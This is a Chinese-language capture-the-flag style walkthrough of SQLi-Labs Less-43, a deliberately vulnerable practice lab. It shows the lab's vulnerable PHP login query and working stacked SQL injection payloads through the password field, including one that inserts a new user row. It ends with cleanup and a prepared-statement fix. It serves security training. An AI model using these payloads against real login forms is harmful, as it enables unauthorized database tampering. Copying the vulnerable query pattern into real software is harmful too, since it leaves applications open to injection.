# SQLi-Labs Less-43 登录框堆叠注入（括号） 通关笔记

> L43 = L42 加了一层括号。
>
> 闭合从 `'` 变成 `')`。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-43 (POST - Stacked Query with twist) |
| 地址 | `http://localhost/sqli-labs/Less-43/` |
| 注入点 | `login_password` |
| 闭合 | **`')`** |

---

## 二、后台代码

```php
$username = mysqli_real_escape_string($con1, $_POST["login_user"]);
$password = $_POST["login_password"];

$sql = "SELECT * FROM users WHERE username=('$username') and password=('$password')";
```

**注意密码外面有括号：`('$password')`**

**闭合符 = `')`**

---

## 三、我的解题步骤

### 步骤 1：确认闭合

```
login_user=admin
login_password=1'
```

**报错（引号不配对）。**

```
login_password=1') -- 
```

**正常（不报错）。**

**说明闭合是 `')`。**

### 步骤 2：堆叠插入

```
login_user=admin
login_password=1'); insert into users(id,username,password) values(94,0x733433,0x733433) -- 
```

> `0x733433` = `s43`

**数据库确认：**

```
id=94, username=s43
```

**实测成功。**

### 步骤 3：清理

```sql
delete from security.users where id=94;
```

---

## 四、原理分析

### 4.1 闭合分析

```sql
WHERE username=('admin') and password=('1')
                                  └┬┘└┬┘
                                引号 括号
```

**你的 payload `1')` 把引号和括号都关掉了。**

### 4.2 和 L42 的差别

| | L42 | **L43** |
| --- | --- | --- |
| 闭合 | `'` | **`')`** |
| 其余 | 一样 | 一样 |

---

## 五、踩坑

### 坑 1：只写 `'`

**括号没闭合 → 报错。**

### 坑 2：用户名注入

**被转义。**

### 坑 3：不验证就以为失败

**堆叠不回显，去数据库看。**

---

## 六、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE username=? AND password=?");
$stmt->bind_param('ss', $username, $password);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `')` |
| 注入点 | 密码字段 |
| 能力 | 堆叠 |

**一句话**：

> **L43 = L42 多一个括号——闭合写 `')`。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
